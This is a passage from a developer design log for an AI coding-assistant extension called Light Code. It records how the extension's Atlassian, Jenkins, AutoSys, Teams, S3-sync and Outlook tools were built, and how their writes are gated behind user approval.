  now runs 5s after the bridge is built and every `s3.syncMinutes` (default 15). Cheap by
  construction: `s3/sync.ts` keeps a `.lightcode-sync.json` manifest of the bucket's *own*
  `lastModified` and size per key, so an unchanged folder costs one listing. **Never compare
  against the local file's mtime** — two clocks, and a machine running ahead would skip a
  colleague's same-size edit. And a tools sync never reloaded the Python registry, so a synced
  tool neither appeared for approval nor reached the docs index; it now does both. Approval is
  unchanged — a synced tool still refuses to load until approved on each machine (§13).

**Follow-ups found the same week (0.117.1).** Automatic sync made two latent Python-tab faults
visible at once. Every tool you publish comes back from the bucket beside its original; 0.110.0
had deliberately reported such a shadowed copy even when identical ("two files, one runs"), which
with sync on became a red line per published tool. **Identical copies are now silent**
(`sameBytes` in `python/registry.ts`); a *differing* copy is still reported, muted rather than
red. And Delete on a "Not loaded" row set a confirmation drawn only in the Registered list, so it
did nothing — while the host deleted `<tools folder>/<name>.py` for *any* row, which for a
shadowed copy is the working tool. Delete now names the exact file, is offered only for the
writable folder, and a bucket copy gets Decline instead (the next sync would undo a delete).
The publish checkbox was labelled "Save new here" and looked for as "publish"; it now says
**Publish new … here**.

**Tool documentation is deliberately not sent to the team pool**, and that is the answer to the
question asked. A tool's documentation describes something callable on *this* machine; a
colleague's model finding a doc for a tool their machine does not have would call it and fail.
Tools travel as *tools* — through a bucket mirror marked `publish` — and each machine documents
what it can actually run, automatically, once approved. §12g's reasoning for keeping tool docs out
of the alias still holds.

**Still open, deliberately:** "Send my skills to the team" publishes every loaded skill, including
ones synced in from a shared bucket, each stamped with the publisher's name. With several people
publishing from one bucket that is duplicate hits with wrong attribution. Raised with the user and
not yet decided; if it is scoped to locally-authored skills, the status check must be narrowed in
the same change (see §the comment on `handleTeamSkillsIndexStatus`).

**Not verified against a live cluster or bucket.** The alias rules match OpenSearch's documented
naming rules; the sync manifest is covered by `s3/sync.test.ts` against a fake bucket.

## 12s. Confluence, tool-returned images, and collapsible settings (0.118.0)

Asked for as: tools to maintain Confluence pages with a PAT, "creative" pages with images and
technical diagrams, reading pages *including their images*, replacing an image, and an onboarding
page that exports reusable JSON and explains how to import it. Plus, from the same session: every
settings tab turned into collapsible, theme-matched panels.

- **Data Center / Server, PAT as `Authorization: Bearer`.** `confluence/client.ts` is hand-written
  over `HttpClient` (invariant 2), like the S3 and vector-store clients. Cloud's email + API token
  is not attempted rather than half-supported. **`confluence` is user-scope only** (invariant 5): it
  names a site and a credential that publishes under the user's name, so a repository able to set
  it would choose where every page goes and what is read back as fact. The token lives in secret
  storage (`confluence:token`); the panel only ever learns whether one is stored (invariant 7), and
  clearing is its own message so a save about the space key can never wipe it. TLS goes through
  `resolveConnectionTls` — no fifth place to configure a CA (§10).
- **Three tools, not seven** (§17). `confluence_write_page` creates *or* updates and carries its
  attachments and diagrams, because create/update/attach are one act to a person. It is in
  `ALWAYS_ASK_TOOLS`. **The preview is computed** (invariant 8): an update is diffed against the
  page's *live* body, a new page is shown whole, every attachment is listed with its source and
  size, and one that **replaces** an existing attachment is marked — replacing an image changes no
  text, which is exactly why it is the easy thing to approve without noticing. The body is optional
  on an update, so an image can be swapped alone. `version` is the one *read*, so a page edited in
  between is refused (409) rather than overwritten.
- **Diagrams** reuse `layoutDiagram` + `diagramSvg`, with the fixed light palette (a page is read in a
  browser, not in this editor). Every label is escaped there, so a diagram cannot carry markup.
- **The download link is refused unless it is relative to the site.** It comes from the server, and
  an absolute link elsewhere would carry the Bearer token to it.
- **Tool results can now carry images** (`ToolResult.images`). A tool message is text on every wire
  format, so the loop sends them as a user message straight after the result — the path a pasted
  mid-turn screenshot already takes, so no adapter changed — labelled as coming from the tool, and
  **only when `supportsVision`**; otherwise the result says they were fetched and not shown, so the
  model never describes a picture it did not see. SVG attachments are returned as their source text
  instead: a model reads a diagram's structure better from that, and no provider accepts SVG.
- **`light_code_export_config`** writes the same file Settings → Export does, through the same
  `buildExport`, so the two cannot disagree about what is shared; its preview is the literal JSON
  and names every credential an importer must enter. Dispatch-only — a rare need. The handbook got
  `confluence` and `team-onboarding` topics so a guide the assistant writes is accurate.
- **On the shared Node host a Confluence token is personal** (`apps/host/src/roles.ts`): a page is
  published as the token's owner, so an admin-set token would make everyone publish as the admin.

### Jira and Bitbucket, and the Atlassian tab

Asked for as a tab where Jira and Bitbucket are configured beside Confluence, **each in its own
panel**. Settings → Atlassian replaces Settings → Tools → Confluence.

- **One REST core, `atlassian/rest.ts`.** All three are DC/Server with a PAT as Bearer over the one
  `HttpClient`, so "send, check the status, turn the error body into a sentence" exists once. It
  reads all three error shapes — Confluence `{message}`, Jira `{errorMessages, errors{field}}`,
  Bitbucket `{errors:[{message}]}` — because the message inside is usually the whole explanation.
- **`atlassian/products.ts` is the one table of what differs**: label, token ref, placeholder, and
  the product's own default fields (`defaultSpace`; `defaultProject`; `defaultProject` +
  `defaultRepo`). The host saves only the fields it declares and the panel renders exactly those,
  so the panel can never offer a default the host drops — the two-constructors bug this project
  keeps paying for.
- **One set of messages keyed by product** (`saveAtlassian{product}` …) rather than three copies.
  Each product saves separately, so a Jira save cannot touch Confluence.
- **Jira: three tools.** `jira_write_issue` creates or updates, and can comment and transition in
  the same call. The preview diffs the description against the live issue, lists every other
  field change, and says in advance when a requested status move does not exist from the current
  status. A comment or move that fails *after* the fields were saved is reported part by part, not
  as a failure of the whole — the edit happened.
- **Bitbucket: five tools, and no approve or decline.** Those are a reviewer's decision
  about somebody's work, under the user's name; an assistant able to approve would make the review
  a formality. Commenting is its contribution. `atlassian.test.ts` asserts neither schema has such a
  field. **Merge was in this list until 0.147.0, and was reversed by the user** ("once it is approved,
  merge to master and tag"). `bitbucket_merge_pull_request` keeps the reasoning true by carrying out a
  review rather than replacing it: `mergeRefusal` requires an APPROVED reviewer, no NEEDS_WORK, no
  conflicts and Bitbucket's own `canMerge`, re-checked in `execute` and sent with the checked
  `version` (a changed PR is a 409). `command` group, in `ALWAYS_ASK_TOOLS` and
  `NEVER_AVAILABLE_TO_SCHEDULES`. A failed tag after a successful merge is reported as that alone.
  Tags try `/rest/api/1.0/.../tags` then `/rest/git/1.0/.../tags` (older servers); `isSafeTagName`
  checks git's ref rules since the name is model-supplied. **Approve and decline stay out.**
  Project and repo are checked as path segments and file paths refuse `..`, because both
  arrive from the model and are interpolated into a URL carrying the token.
- **Bitbucket files are read through REST `browse`, never the web `/raw/` URL** (0.146.0, reported:
  pull requests listed fine, files went to a SAML SSO page, more token permission changed nothing).
  A PAT is accepted on `/rest/` only; behind SAML every web URL is redirected to the identity
  provider and the redirect is followed. `AtlassianRest.json` now names an HTML body as a single
  sign-on login page rather than failing in `JSON.parse`. **Keep every Atlassian call under `/rest/`.**
- **Teams messages are opened, never sent** (`office/teams.ts`, `teams_open_chat`, `office.teams`).
  Asked for with Graph ruled out. Nothing local can send: new Teams has no automation interface and
  synthesised keystrokes can land in the wrong window. The `msteams:/l/chat/0/0?users=&message=` link,
  handed to `explorer.exe` as an argument (no shell), opens the installed client with the compose box
  filled, under the user's own account; they press Send. Light Code opens no connection. In
  `ALWAYS_ASK_TOOLS` and `NEVER_AVAILABLE_TO_SCHEDULES`; links over ~2000 characters are refused.
  **`send: true` presses Enter** (asked for directly after being told the risks; same release). Never a
  blind keystroke: `enterScript` (fixed PowerShell, no model text, `-EncodedCommand`) waits up to 20s
  for an `ms-teams`/`teams` window to be foreground and unchanged for 2.5s, re-checks the same window
  immediately before `keybd_event(VK_RETURN)`, and otherwise presses nothing and reports NOT sent. The
  preview says AND SEND IT. Verified against real PowerShell 5.1 in dry mode (it saw `code` in front
  and refused). `SendKeys` stays banned by test. It cannot confirm delivery and says so.
  **Sending is the default reading of "message X"** (the user, next day: "it should just send it"). The
  description tells the model `send: true` whenever asked to message/tell/inform someone, and to omit
  it only for a draft. The approval prompt is unchanged and still says AND SEND IT.
- **Review and Variables tabs are server-only** (0.121.0, reported from Fire Code: "lot of tabs I don't
  use"). The host answers `requestReviews`/`requestVariables` only when `roles.shared`; the panel shows
  a tab once answered, so a local run (Fire Code always, `light-code` without `--server`) has neither,
  like the VS Code extension. Saved user variables still apply; Fire Code's Environment replaces them.
  `localTabs.test.ts` drives a running server.
- **"Write commit message" on VS Code's Source Control title bar** (`apps/vscode/src/commitMessage.ts`)
  carries Light Code's own mark in light and dark variants (`resources/commit-message-*.svg`), never `$(sparkle)` - that is Copilot's, and the user asked for ours to be told apart. It calls `ChatBridge.writeCommitMessage`, the same function Fire Code's "Write with agent" uses, so the
  two cannot describe a change differently. VS Code commits what is staged when anything is, so that is
  what it describes (`preferStaged`); Fire Code adds everything, so it describes everything. Reached
  through the built-in git extension's API; a message already typed is replaced only on confirmation.
- `jira` and `bitbucket` are **user-scope only** (invariant 5) and both writers are in
  `ALWAYS_ASK_TOOLS`. The share section became **Atlassian**, covering all three blocks and naming
  each token as a credential the importer must enter.

**Not verified against live Jira or Bitbucket** — against fakes only, like Confluence.

### Settings panels (`settings/Panel.tsx`)

- **Only theme tokens**, and the user's accent marks the open panel — so panels follow light, dark,
  high contrast and a chosen accent with nothing of their own to keep in step.
- **Collapsed means hidden, not unmounted.** Unmounting would discard a half-typed form the moment
  somebody tidied the tab. It also means every existing render test kept passing: collapsed content
  is still in the DOM.
- **Open/closed is remembered per panel id** in webview storage, with a default per panel (the part
  of a tab people come for is open). `forceOpen` holds one open while something inside it is in
  progress — an import chooser appearing inside a closed panel would be a click that did nothing.
- **Never define a component inside a render and render it as `<Inner />`.** It is a new type every
  render, so React remounts it on each keystroke and an input loses focus after every character.
  The MCP tab's server list is called as `serversBody()` for exactly that reason; the Skills and
  Python lists were lifted to module level instead.

**Not verified against a live Confluence.** The client and tools are covered by
`confluence/confluence.test.ts` against a fake site; storage-format quirks of a particular Confluence
version (SVG rendering in `ac:image` especially) are the first thing to check.

## 12t. Search without ripgrep, Jira without limits, approvals that answer (0.119.0)

Three reports from real use, fixed together.

- **"Search breaks very often, complaining ripgrep is missing."** Nothing on the development machine
  had ever logged it, and every install carried its `rg.exe` — so the cause was not the update race
  0.86-era `createRipgrepResolver` already handled. The likely one is a managed machine refusing
  programs under the user profile (AppLocker, WDAC, antivirus), which is exactly where VS Code puts
  extensions: the file **exists and never starts**. Existence checks cannot see that, so:
  - the resolver **runs** each candidate once (`rg --version`, memoised per path) before using it,
    and tries VS Code's own ripgrep (`vscode.env.appRoot`, three historical layouts) after ours —
    policy already lets that one run, or VS Code's search would not work;
  - and when nothing runs, `search_files` and recursive `list_files` use `tools/nativeSearch.ts`, a
    plain-Node walk and search. A **spawn** failure (string errno) falls through to it; ripgrep's own
    failure (numeric exit, e.g. a bad pattern) is still reported, so a real error is never masked.
  The fallback matches ripgrep's output shape and `.gitignore` handling, including `.git/info/exclude`
  and the global excludes file — a real-repository comparison found that gap, and the file lists now
  agree exactly. `nativeSearch.test.ts` compares against a real ripgrep where one is installed.
  Why it mattered beyond search: told "search is unavailable", the model ran `rg` through
  `execute_command`, which is not on PATH and prompts every time. **The fix for "it keeps asking" was
  making the tool not fail, not widening the safe list** — `rg --pre` runs a program, so `rg` does
  not belong on it.
- **Jira could not attach, show an image, or set a component** — the write tool knew five fields.
  It now has named parameters for the common ones, `fields` for **anything else by id** (applied
  last, so it wins), links through `update.issuelinks` (whose direction semantics are unambiguous,
  unlike the top-level `issueLink` endpoint), and the attachment and diagram upload Confluence had —
  moved to `atlassian/uploads.ts` so both products share one gate (invariant 6, through
  `resolveToolPath`). `jira_project` exists so custom field ids and allowed values are *looked up*
  rather than guessed. The preview names a component, version or person Jira would refuse; an
  ambiguous person is refused with candidates rather than assigned to the first match.
  **Not verified against a live Jira** — against fakes only, like the rest of §12s.
- **Approve all looked broken.** Approving loads each tool into the worker, seconds apiece, and the
  panel changed only when the last finished. `pythonApprovalProgress` is posted per tool; on click the
  UI shows a spinner on the tool being checked (the first busy row — the host works through them in
  list order), "Queued" on the rest, and "Checking N of M" with a determinate bar, hiding each row as
  it succeeds (spinner and bar: 0.119.1). **Motion was asked for explicitly**: a still label over several seconds per tool still
  reads as hung, which was the original complaint. The busy state clears on the closing
  `pythonApprovalProblems` (sent *after* the refreshed status, so nothing flickers back) and on any
  `error`, so a thrown approval cannot leave rows stuck. The review source is now highlighted with
  the same tokenizer as chat code blocks.

## 12u. Projects on a shared cluster and bucket (0.120.0)

Asked for because many teams share one OpenSearch cluster and one S3 bucket, and nothing said which
skill, tool or index belonged to whom.

- **`project.name`, Settings → Project.** `config/project.ts` owns it and everything derived from it.
  User-scope only *and* per project: stored under `workspaces` through `saveForWorkspace`, the split
  `approvals` established (§12d). Blank means the folder name.
  **Configured and derived are different questions on purpose.** Labels take the folder name when
  nothing is set; **index names change only for a configured name** — deriving a prefix from the
  folder would have renamed every existing index on upgrade and quietly re-embedded it.
- **Derived index names lead with the project** (`<project>-<prefix>-<owner>-<digest>`); the digest is
  unchanged, so old and new differ only by the prefix. Typed names (`embedder.indexName`,
  `retrieval.docsIndex`/`skillsIndex`) are never touched. `rag/renameIndexes.ts` copies existing
  indexes to the new names with `scan`+`upsert` (every backend has both), stamping `project` on each
  document, and copies the `<index>@<store>` bookkeeping so the next run is incremental. **The old
  index stays**: nothing in Light Code deletes a collection, and on a shared cluster that is the
  owner's call. A codebase index run does the copy itself when it finds the old manifest.
- **Skills and tools carry `author`, `project`, `version`, `updated` in the file** —
  `sharing/attribution.ts`. Frontmatter for skills, `__author__`-style string assignments for tools,
  placed after the module docstring and `__future__` imports or both would break. Author and project
  are **filled, never replaced**; version and time are set on every save Light Code makes (version =
  one more than the file replaced; an unversioned existing file counts as 1, as the user specified).
  **The stamped text is computed once and reused by the write** (`label()` in both writers): preview
  and execute run at different moments, and a second timestamp would write — and for a tool, pin —
  bytes nobody approved.
  Labelling existing files fills gaps only, dates each by its own mtime, and **re-pins an approved
  tool only when the file before labelling was exactly the approved bytes** (`repinApproval`). The
  tempting alternative — hashing with the label lines stripped — was rejected: an approved tool can
  read its own `__version__`, so a line excluded from the hash is behaviour that can change unreviewed.
  Other machines re-approve the labelled version once; their pins are theirs.
  Team skill publishing now uses a skill's own author/project before the publisher's — the §12r open
  question about synced skills being attributed to whoever pressed the button.
- **A bucket folder marked "Publish" is where new skills and tools are *saved***, not just copied to
  (reported: with a bucket chosen, new ones still appeared under `.lightcode`). Unless `skills.dir` /
  `python.toolsDir` is set, which still wins. The project folder stays in the search path, read-only,
  so what is already there keeps loading; "Upload all existing" and "copy from an old folder" keep
  reading the project folder (`managedFolderFor`), which is where existing files are.
  `pythonFolders(config)` is the one answer for all four `python.configure` calls.
  A skill kept as `name/SKILL.md` was uploaded as `name.md`; with the bucket as the save folder that
  would sync back a duplicate, so `onSaved` now receives the real relative path.
- **Python tools say which packages they lack.** `python/missingPackages.ts` reads PEP 723
  declarations and imports (docstrings stripped first — prose saying "import data from…" must not
  suggest installing a package called `data`), then asks the environment in one interpreter start via
  `importlib.metadata` / `find_spec`, neither of which imports anything. A loaded tool's description
  leads with what it needs; a `No module named` failure carries advice; the approval card lists them
  with an Install button. `install_python_packages` is `command`, **always asks, never scheduled**, and
  its preview is built by `installArguments`, the function that runs it; names are validated as
  requirements and follow `--`, so nothing a model writes can become a uv option.
- On the shared Node host, `runIndexRenames`, `runProjectStamp` and `installPythonPackages` are
  admin-only — none matches a mutating prefix, and all three write to what every user shares.

- **AutoSys in the DevOps tab, and no "Always allow" where it would lie (0.123.0).** AutoSys rides the
  same product table and REST core: username and password (secret ref `autosys:password`) as HTTP
  Basic against the REST web services (AEWS). **The paths are templates** (`DEFAULT_AUTOSYS_PATHS`,
  overridable per key in `autosys.paths`) because AEWS has been reshaped across releases and the
  job-log endpoint varies most; when a server has none, `autosys_job_log` names the job's output
  file and machine rather than failing bare. Seven tools: five read (find, definition, status,
  log, **dependencies** — upstream conditions parsed from `condition` with each named job's status
  and whether it is met, following unmet ones; downstream by scanning conditions, capped at 300
  definitions) and two that change production schedules (`autosys_send_event`, `autosys_apply_jil`),
  in `ALWAYS_ASK_TOOLS` and `NEVER_AVAILABLE_TO_SCHEDULES`. **Not verified against a live AutoSys.**
  The approval prompt showed "Always allow" for `ALWAYS_ASK_TOOLS` too — pressing it recorded a rule
  the policy never reads. `approvalRequest.alwaysAsk` now hides it, and `App.tsx` assigns the
  approval message whole instead of copying fields (the defect shape §19 keeps recording).
  Product table entries now carry their own `tokenLabel`/`tokenHint`.
- **A newer window's settings survived only until an older window saved (0.122.1).** Reported as
  Jenkins not appearing in a second VS Code window while Jira did. Windows share `config.json`, but
  each runs the extension version it started with, and `parseConfig` drops keys the schema does not
  list — so an un-reloaded 0.121 window saving *anything* rewrote the file without `jenkins`.
  `ConfigManager.saveNow` now carries unknown **top-level** keys through unchanged. Only top-level:
  inside a known block, a missing key may be a deliberate removal (clearing a `tokenRef`), so nested
  unknown fields still drop — add new settings as new top-level keys where a mixed-version window
  matters. Versions before 0.122.1 still strip; every window must be reloaded after an update.
- **Jenkins, and the Atlassian tab became DevOps (0.122.0).** Jenkins rides the same table
  (`atlassian/products.ts`), REST core and messages as Confluence, Jira and Bitbucket — a fourth
  copy of "site + token + TLS + error wording" was the alternative. One difference: Jenkins API
  tokens go as HTTP Basic with the user id (`AtlassianConnection.username`); with no user id the
  token goes as Bearer, which some SSO plugins accept. Single sign-on users still have API tokens
  (`/me/security`), and those bypass SSO for REST. Nine tools in `atlassian/jenkins.ts`: six read
  (find jobs, job, build with stages/tests/changes, log streamed — tail, search or one stage's failed
  steps — queue and offline agents, the declarative linter) and three that act on shared CI
  (start, stop, **try a local Jenkinsfile via Replay** and wait for the result), all `command`, in
  `ALWAYS_ASK_TOOLS` and `NEVER_AVAILABLE_TO_SCHEDULES`. **Logs are streamed** — only a bounded tail or
  the matching lines are ever held, because a console log can be hundreds of megabytes.
  **Job configuration can be written since 0.184.0**, reversing "no tool edits job configuration" at the
  user's request ("create jobs or modify jobs or clone from an existing job ... give new parameters", "always
  as permission, no always allow"). `jenkins_write_job`: create / copy / update over `createItem` and
  `config.xml` (application/xml, crumb as for every POST). A copy is the source's config.xml created under
  the new name - not `mode=copy` - so the diff the user approves (against the source) is exactly what is
  sent. Parameters are structured (`atlassian/jenkinsConfig.ts`, no XML library: element scanning, values
  escaped, everything outside the parameter block left byte for byte); anything else is exact
  find/replace, each matching once. `command`, in `ALWAYS_ASK_TOOLS` (so no "Always allow") and
  `NEVER_AVAILABLE_TO_SCHEDULES`, hidden by readOnly. Never deletes, never creates or copies over an
  existing job, and refuses when the config read for the preview no longer matches Jenkins (no ETag, so the
  text is compared). A CSRF crumb is fetched only when Jenkins asks (API-token requests are
  exempt on current Jenkins). The tab id is `devops`; `atlassian` still opens it via `RENAMED_TABS`.
  The share section stays `atlassian` internally, gains `jenkins`, and strips `jenkins.username`.
  **Import writes only the chosen sections** (asked: does it leave the rest alone? — not quite): it
  used to save the whole merged view, copying per-project and repository values into global settings.
  Old VSIX files are now removed by `scripts/remove-old-vsix.mjs` before each package.
- **Five reported faults (0.121.2).** (1) *Run did nothing in a demo.* A manual run hitting a busy
  bridge — a reply still finishing, very likely the one that created the schedule — was skipped with
  a log line; it now waits (up to 15 minutes) and says so, and announces start and finish. Worse:
  `post` withholds `error` during a background run, and `handleSendMessage` reports failures as
  messages rather than throwing, so **a failed run was recorded as a success** with an empty summary.
  Errors are now collected (`backgroundRunErrors`) and turn the run into a failure with a
  notification. (2) *Python tab "off" with tools on:* the manager was configured only on send, save or
  decline; `requestPython` now configures from saved settings first (skipped mid-turn). (3) *MCP
  add form showed the last script:* the last browsed path and detected interpreter live in the app
  and outlive the form, and its effects applied them on mount; it now reacts only to changes made
  while open. (4) *Clone* is a labelled button that opens the form prefilled under `name-copy`,
  creating nothing until saved — the old icon-only Duplicate went unnoticed. (5) *Project settings in
  export/import:* a `project` share section; the host writes an import to the **open project**
  (`saveForWorkspace`) and keeps `project` out of the global save in every case. `reportedFixes.test.ts`
  pins (1) and (2) by reading `bridge.ts`.
- **Labelling never guesses author or project** (0.121.1, raised by the user: the existing files
  are mixed). The first version filled missing labels with *this machine's* author and project on
  every file in the folders we save to — which, once a publishing bucket became the save folder,
  included every other team's synced files, and the job then **uploaded** them. A wrong label is
  worse than none: it sorts another team's skill into this project and spreads on the next sync,
  while an unlabelled file loses nothing (project searches include unlabelled items).
  Now only facts are automatic (version 1, the file's mtime), and only outside the bucket. Author
  and project are written to rows the user ticked, with values they chose; `handleProjectStamp`
  never reads `indexOwner`/`projectName`. Evidence is *offered* in the preview and applied nowhere:
  the git author of the adding commit (`git log --diff-filter=A --relative`), or a team-index hit
  with the same name and identical text. Bucket rows change only when ticked. The same reasoning
  reached `stampRevision`: saving an **existing** unlabelled file no longer labels it with whoever
  saved it — the defaults apply to new files only. `labelledWrites.test.ts` pins the handler's
  rules by reading `bridge.ts`.
- **Every shared name lives in Settings → Project** (0.120.1, asked for directly). The author
  (`identity.owner`, hand-edit only until now), the index prefix, an optional fixed codebase index
  name, the team codebase aliases with "Attach alias", and the whole Team skills panel moved there
  from Search and Skills. They are one decision — how this machine appears in a shared cluster — and
  had been spread across three tabs, with the prefix and alias saveable only *with the embedding
  model*. `saveProjectNaming` saves one box at a time (absent = unchanged, empty = cleared) and
  carries both blocks forward; Search's `saveEmbedder` now sends the model only, which the host
  already read as "names unchanged". The Search tab still shows the resolved names read-only, beside
  the button that sends the code there.

- **Skill and tool searches are scoped to the project** (0.121.0). `sharing/scope.ts` owns the rule
  both `search_docs` and `search_team_skills` use: by default this project — under its configured
  *and* folder name, since skills labelled before a name was set are still its — plus anything
  unlabelled, because built-in and MCP tools belong to no project and older skills carry no label.
  The model passes `project` ("all" or a name) and `author` when the user asks; a named project or
  author means exact matches. `project.searchScope` (Settings -> Project, per project) changes the
  default to *Only mine* or *Everything*; an explicit request always wins.
  `search_docs` judges scope against the **live** tool or skill, not the index, so a relabelled skill
  is scoped correctly without a reindex, and over-fetches to make up for what it drops; the result
  says how many were left out, so a narrow search never reads as an empty one. `search_team_skills`
  searches colleagues' collections, so there the filter goes into the engine
  (`VectorSearchOptions.project`, like `owner`): OpenSearch `terms` or missing-field, Qdrant
  `should` with `is_empty`, Chroma `$in` — except "or unlabelled", which Chroma cannot express and is
  filtered after an over-fetch. The author filter is the existing owner filter, since a published
  skill's owner is its author.
  The handbook got the recent work (bucket save folder, labels, missing packages, approval progress,
  ripgrep fallback, search scope), and `topics.test.ts` pins the questions people ask about it.

**Not verified against a live cluster or bucket** — the copy is covered against an in-memory store,
the bucket save path by reading `bridge.ts`. The package check *is* verified against a real
interpreter.

## 12v. Replies, reactions, and AutoSys behind a gateway (0.125.0)

**Reply and react** (asked for: reply to a specific message; react so the agent focuses on the right
solution; would reacting to the thought process help?). `agent/feedback.ts`.
- **Both become words in the user's next turn**, written by `composeUserText` — the host for the
  model, the panel for the live bubble, so the two cannot disagree. A model has no channel for "a
  thumbs-down on paragraph three" except text; anything subtler would be a control that reaches
  nothing. It also means the saved transcript shows what was pointed at.
- **Select part of a message first and only that part is quoted.** "This is wrong" about a whole
  answer leaves the model guessing which part. `clipQuote` is idempotent (the ellipsis counts against
  the limit) because the panel clips and the host clips again.
- **Reactions never start a turn.** Held host-side (the webview can be rebuilt any moment), delivered
  with the next message or at the next step of a running turn via `drainQueuedMessages` — the
  earliest any input can reach a model mid-turn. A pending one can be withdrawn; a delivered one is
  locked, because taking it back would change the button and not what the model was told.
- **On a thought process it steers, it does not edit.** Reasoning already done cannot change, and
  most providers do not show a model its earlier reasoning at all, so the quote is how it learns
  which line of thought was meant. 👎 mid-turn is the useful case. The controls appear only once the
  thinking is expanded: reacting to reasoning you have not read is a guess.

**AutoSys through an API gateway** (asked for: Apigee — a token from one URL with a client id and
secret and certificates, used against another URL). `autosys.auth`, `atlassian/autosysGateway.ts`.
- **The provider `ApigeeMtlsAuthStrategy`, reused**, not a second implementation: refresh,
  single-flight and the one 401 retry are the ones already confirmed against a real Apigee.
  `AtlassianRest` takes it as `connection.auth` and retries once on 401 **only** with a gateway
  token — a rejected password would be rejected again and can lock an account.
- **`clientAuthentication`** (`body` default, or `header`) was added to the shared strategy: many
  gateways want the client id and secret as RFC 6749 Basic, and the wrong one is a 401 that reads as
  a bad secret. The form says to try the other when the secret is known to be right.
- Certificates go through `resolveConnectionTls` (no fifth place for a CA, §10): the machine
  certificate applies unless the block names its own, and the same one is presented to the token URL
  and the API. A word-ending header prefix gets its space (`Bearer` would send `Bearerabc…`).
- **The DevOps save replaced the whole `autosys` block**, so every save of the form erased hand-set
  `paths` — and would have erased the gateway. Both are carried through now.
- The strategy is cached per auth block and certificate hash so the token is reused; saving the
  gateway drops it. Secrets: `autosys:clientSecret`, `autosys:certPassphrase`; export names them.

**The gateway had its own Save button, and that was wrong** (0.126.1, reported: everything filled in,
and Test connection still said "save the site address and token first"). People press the Save at
the bottom of the panel; it stored the address and dropped the gateway, so Test fell back to wanting
a password. Worse, save refusals were posted as `error`, which renders in the chat transcript —
invisible from Settings — so a refused save looked like nothing happening. Now: one Save carries the
gateway in `saveAtlassian`, applied **after** the site settings in the same handler (two messages
would each overwrite the block the other had not seen); typing a token URL ticks the gateway;
refusals come back as the panel's own status line; and Test names exactly what it is waiting for, on
the page. `AutosysGateway.test.tsx` replays the report.

**Token and Basic together** (`auth.sendBasic`, reported: the gateway needs its token *and* AutoSys's
username and password). **The token request carries the consumer key and secret alone** - the username
and password go only on AutoSys calls; `autosysGateway.test.ts` pins that the token call never carries
them, and the panel uses Apigee's names (consumer key / consumer secret). `withBasicCredentials` adds `Basic user:password` from the panel's existing
username and password (no new secret) after the gateway's headers, in `basicHeaderName` (default
`Authorization`). One header holds one value, so the save refuses the two sharing a header and says
to move the token to a gateway header such as `x-apigee-token` — sending both would silently keep
whichever was written last, a 401 with nothing to say which check lost. The panel warns before Save.

**Not verified against a live gateway or AutoSys** — the flow is covered end to end against a fake
that issues tokens at one host and serves the API at another.

## 12w. The project carries its own source (0.126.0)

Asked for: *"in my office i dont have access to github, i want to continue the building of this
extension from my office"* — a button beside Help that exports the source as a compressed folder
that opens in VS Code and builds, to carry on with Claude.

- **Built at package time, copied at click time.** `scripts/source-archive.mjs` writes
  `apps/vscode/dist/source.zip` from `esbuild.mjs`; the button (`exportSource`, shown when
  `HostServices.sourceArchive` is set) only asks where to save and copies it. The extension has no
  repository to read, and a zip made at build time is exactly the source of the running build.
- **What git tracks plus new uncommitted files** (`ls-files --cached --others --exclude-standard`),
  so `.gitignore` already excludes build output; minus `docs/gifs` (48 MB of demo animations) and
  packaged artefacts. Without `.git` — an export being re-exported at the office — it walks the
  tree with the same exclusions. The whole repository, unlike `apps/host/sourcePack.mjs`, which is
  the Node half for `--export-code` and text-only.
- **Zip, hand-written** (deflate + CRC table, fixed timestamps so an unchanged tree gives an
  identical file): Windows opens it with nothing installed, and a library would be one more thing
  the office build must fetch. Binary files go byte for byte — the icons are needed to package.
- **`START_HERE.md` is generated into the folder**: Node and pnpm, `pnpm install --ignore-scripts`
  (ripgrep is then absent, and the built-in search covers it), build/test/package, the host and
  JetBrains builds, `git init` (the export has no history), and CLAUDE.md as the context.
- **Verified by the round trip, which is the only real test**: extracted, installed, built, all
  tests, packaged, VSIX smoke-tested. The first attempt "failed" with esbuild and rg `ENOENT` while
  both files were present — the extraction path was past Windows' 260-character limit, which
  CreateProcess reports as not found. Real at the office too, so `START_HERE.md` says to extract to
  a short path. `sourceArchive.test.ts` pins the file list and reads the zip back with plain zlib;
  the VSIX smoke test checks the archive is in the package.
- **The JetBrains plugin had two deprecated-API uses** reported by Marketplace verification:
  `ProcessAdapter`, replaced by implementing `ProcessListener` directly (0.2.2).

## 12x. Waiting, and AutoSys for many jobs at once (0.128.0)

Asked for: "tools to wait and look for things when needed", and AutoSys status and details for
several jobs, or every job a pattern matches.

- **`wait` only waits** (`tools/wait.ts`, `always` group, up to 900s). The tempting "wait until this
  tool's result matches" would run another tool inside its own `execute`, which is exactly what the
  loop's `call_tool` unwrapping exists to prevent — a tool run behind another's approval. So the
  pattern is check, wait, check: every look is an ordinary, gated call. **It ends the moment the user
  types or reacts** (`ToolExecutionContext.hasNewUserInput`, fed from the queue and pending
  reactions), so a long wait never holds up a reply. It reaches nothing, so it is in
  `ALWAYS_AVAILABLE_TO_SCHEDULES`. Each check and wait counts toward the step cap, deliberately —
  that cap is what stops an unattended poll running for ever.
- **`autosys_status` takes `jobs`** (names and patterns together) and `only` as one status or
  several; jobs matched twice are one job; the answer leads with a count by status and puts failures
  first. **`autosys_job` takes `jobs` or `pattern`** and `fields`: up to ten full definitions, beyond
  that one line per job unless `fields` names the attributes (matched as `start_times` or
  `startTimes`). Lookups run four at a time, in the order asked. A name that is not found is named,
  and the rest are still answered — one bad name must not cost the other forty.

## 12y. Outlook that does not give up (0.129.0)

Reported: "many times it is not reading email from outlook and says outlook might be busy", worst when
searching for old mail. Five causes, fixed together; `office/outlookResilience.test.ts` pins each.

- **One stuck call failed every request behind it.** The helper answers one request at a time; a
  timed-out COM call kept running inside it, and everything queued behind it timed out too — the
  repeated "busy". A timeout now **restarts the helper** (process tree, §16), rejects what was waiting
  with a reason, and the next request re-attaches in about a second. A replaced helper exiting late
  must not clear its successor (`if (this.child !== child) return`).
- **"Busy" was retried for ~3 seconds, tuned for an Excel cell edit.** A **COM message filter**
  (`IOleMessageFilter` via `CoRegisterMessageFilter`, `-Sta` on the command line) now retries
  RETRYLATER/REJECTED inside every call for up to 30s. Verified compiling and registering in real
  Windows PowerShell 5.1. If it cannot register, the worker carries on as before.
- **A busy health check dropped the handle**, sending a busy Outlook through a fresh attach that it
  also refused, reported as not running. Busy codes now keep the handle; disconnected codes
  (Outlook restarted) clear it and retry once.
- **The busy advice said "Excel" for Outlook.** It names the application now, and the Outlook timeout
